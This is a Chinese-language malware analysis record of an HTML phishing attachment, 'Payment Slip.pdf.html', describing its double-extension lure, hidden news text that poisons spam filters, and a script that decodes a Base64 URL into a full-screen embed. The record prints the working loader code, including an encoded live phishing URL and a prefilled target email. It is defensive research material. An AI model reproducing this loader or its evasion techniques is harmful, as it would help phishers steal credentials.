# [sample] WebPhish_BayesianLuxuryNews_7dbfcd67（付款单双扩展名 HTML 嵌入隐藏奢侈品新闻贝叶斯投毒与 TextDecoder 动态覆盖层加载）

* **攻击类型**：Web 邮件附件钓鱼（HTML Attachment Phishing）· 隐藏文本 NLP/贝叶斯投毒（Hidden CSS Cloaking & Text Poisoning）与全屏 `<embed>` 动态重定向加载
* **活跃时间与地区**：2026-09-29 首次捕获 · 面向企业邮箱收件人（样本中预设片段邮箱涉及 `fordpassconnect.com`）；原始档案未披露具体受害区域、感染规模与涉案金额
* **涉事软件与样本**：
  * **诱饵附件名称**：`Payment Slip.pdf.html`（`.pdf.html` 双扩展名伪装付款凭单；`7,624` 字节；页面 `<title>` 为空）
  * **恶意家族**：`BayesianPoison-HTMLPhish`
  * **下游加载地址与预设目标**：`hxxps://audviser[.]eu/images/POO.html#info@fordpassconnect.com`（由 Base64 字符串 `aHR0cHM6Ly9hdWR2aXNlci5ldS9pbWFnZXMvUE9PLmh0bWw=` 解码后拼接目标邮箱锚点生成）
  * **SHA-256**：`7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/BayesianPoison-HTMLPhish_7dbfcd674e52_7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/BayesianPoison-HTMLPhish_7dbfcd674e5261d4.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：双扩展名付款单邮件附件投递

* **行为序列与强迫交互**：
  1. 攻击者通过电子邮件向目标投递名为 `Payment Slip.pdf.html` 的附件，利用 `.pdf.html` 双扩展名在部分邮件客户端或未开启扩展名显示的文件管理器中伪装为 PDF 付款凭单，诱导收件人双击打开。
  2. 为规避企业邮件安全网关基于文本内容与词频模型的静态钓鱼分类器检测，攻击者在 HTML 文档主体中填充了整篇与金融登录毫无关联的真实财经/奢侈品消费新闻报道，实施 NLP/贝叶斯文本投毒。
* **真实诱骗原话 / 界面文案**：

> **【诱饵附件命名与伪装形态】**
> * `"Payment Slip.pdf.html"`（英语：“付款单.pdf.html”，以双扩展名伪装 PDF 财务凭单）

#### 阶段 2：隐藏 CSS 段落投毒与浏览器无感渲染

* **行为序列与强迫交互**：
  1. 受害者双击打开 `Payment Slip.pdf.html` 后，本地默认浏览器开始解析渲染 HTML 文档。
  2. 文档头部 `<style>` 定义了 `.quauk { display: none; }`，将包裹在两段 `<p class="quauk">` 标签中的长篇东南亚与中国奢侈品消费新闻（引述 CNA TODAY 报道、上海受访者、Bain & Company 2025 年研究及 ESSEC 商学院学者观点）完全隐藏，使终端用户屏幕上看不到任何新闻正文，从而降低静态文本检测命中率而不暴露异常排版。
* **真实诱骗原话 / 界面文案**：

> **【HTML 内嵌隐藏投毒正文（`display: none` 屏蔽不可见）】**
> * `"As luxury demand dampens in traditional strongholds like China and the US, Southeast Asia is emerging as a surprising bright spot, driven by rising affluence, tourism and a more intentional approach to indulgence."`（英语：“随着中国和美国等传统主力市场的奢侈品需求降温，东南亚正成为令人意外的亮点，这得益于富裕程度上升、旅游业以及更注重实质体验的消费观念。”——用作静态词频稀释的隐藏新闻文本节选）
> * `"It satisfied my vanity for a moment. But emotionally, I didn’t feel truly fulfilled... It was a hard blow to my bank account."`（英语：“它一瞬间满足了我的虚荣心……这对我银行账户是一次沉重打击。”——隐藏新闻文本中偶含 `"bank"` 字样但与钓鱼界面无关）

#### 阶段 3：本地脚本动态解码与全屏 `<embed>` 覆盖层挂载

* **行为序列与强迫交互**：
  1. 夹在两段隐藏 `<p class="quauk">` 之间的 `<embed id="kuk" src="#" style="position:fixed; top:0; left:0; bottom:0; right:0; width:100%; height:100%; ... z-index:999999;">` 在页面加载后立即执行内联 `<script>` 匿名箭头函数。
  2. 脚本避开明文 DOM ID 字符串，调用 `new TextDecoder().decode(new Uint8Array([107,117,107]))` 运行时还原目标元素 ID `"kuk"`，再通过 `atob("aHR0cHM6Ly9hdWR2aXNlci5ldS9pbWFnZXMvUE9PLmh0bWw=")` 解码出真实外部 URL `hxxps://audviser[.]eu/images/POO.html`。
  3. 脚本将 `element.src` 赋值为 `hxxps://audviser[.]eu/images/POO.html#info@fordpassconnect.com`，在不发生浏览器地址栏顶层 URL 跳转的情况下，以 `z-index:999999` 全屏铺满当前窗口并透传目标邮箱锚点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 HTML 为无可见交互提示的透明加载器，视觉界面完全由下游远程页面接管）。

#### 阶段 4：下游远程钓鱼页加载与凭据窃取边界

* **行为序列与强迫交互**：
  1. 浏览器通过全屏 `<embed>` 加载位于欧洲域名 `audviser[.]eu/images/POO.html` 的远程页面，并借助 `#info@fordpassconnect.com` 锚点自动识别或预填受害者邮箱，伪装为与付款单对应的文档查看/邮箱登录验证页以诱导输入密码。
  2. 静态实测边界说明：本地落盘的 `Payment Slip.pdf.html` 文件自身不含任何 `<form>` 或 `<input type="password">` 控件，其实际凭据采集界面完全托管于外部远程路径 `audviser[.]eu/images/POO.html`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远程下游落地页未包含在本地单包样本内）。

---

### 真实样本静态逆向与代码对抗特征

* **隐藏样式表与分段文本投毒结构**：
  * 利用 `.quauk { display: none; }` 将大段真实英文商业新闻切分为上下两块 `<p class="quauk">`，将核心恶意加载标签夹在中间，拉高良性词频并打断基于头尾字节切片的简单特征匹配：
```html
<style>
    .quauk{
        display: none;
    }
</style>
```
* **全屏置顶 `<embed>` 与字节数组动态定位 + Base64 URL 解码**：
  * 未使用常见 `window.location` 直接跳转或 `<iframe>`，而是使用固定全屏 `<embed id="kuk">` 配合 `TextDecoder` 解码字节数组 `[107,117,107]` 定位 DOM 节点并拼接目标邮箱 Hash：
```html
<embed id="kuk" src="#" style="position:fixed; top:0; left:0; bottom:0; right:0; width:100%; height:100%; border:none; margin:0; padding:0; overflow:hidden; z-index:999999;"></embed>

<script>
(() => {
    const encoded = "aHR0cHM6Ly9hdWR2aXNlci5ldS9pbWFnZXMvUE9PLmh0bWw=";
    const target = new TextDecoder().decode(
        new Uint8Array([107,117,107])
    );

    const element = document.querySelector(`#${target}`);

    if (element) {
        element.src = `${atob(encoded)}#info@fordpassconnect.com`;
    }
})();
</script>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 HTML 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`BayesianPoison-HTMLPhish`；原始文件名 `Payment Slip.pdf.html`）
  * **SHA-256**：`7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/BayesianPoison-HTMLPhish_7dbfcd674e52_7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/BayesianPoison-HTMLPhish_7dbfcd674e5261d4.html`
  * **本地历史归档样本路径**：[7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7dbfcd674e5261d4/7dbfcd674e5261d4371f94eba86640a0913abebfad875b932091cec4dba9dac9.html)
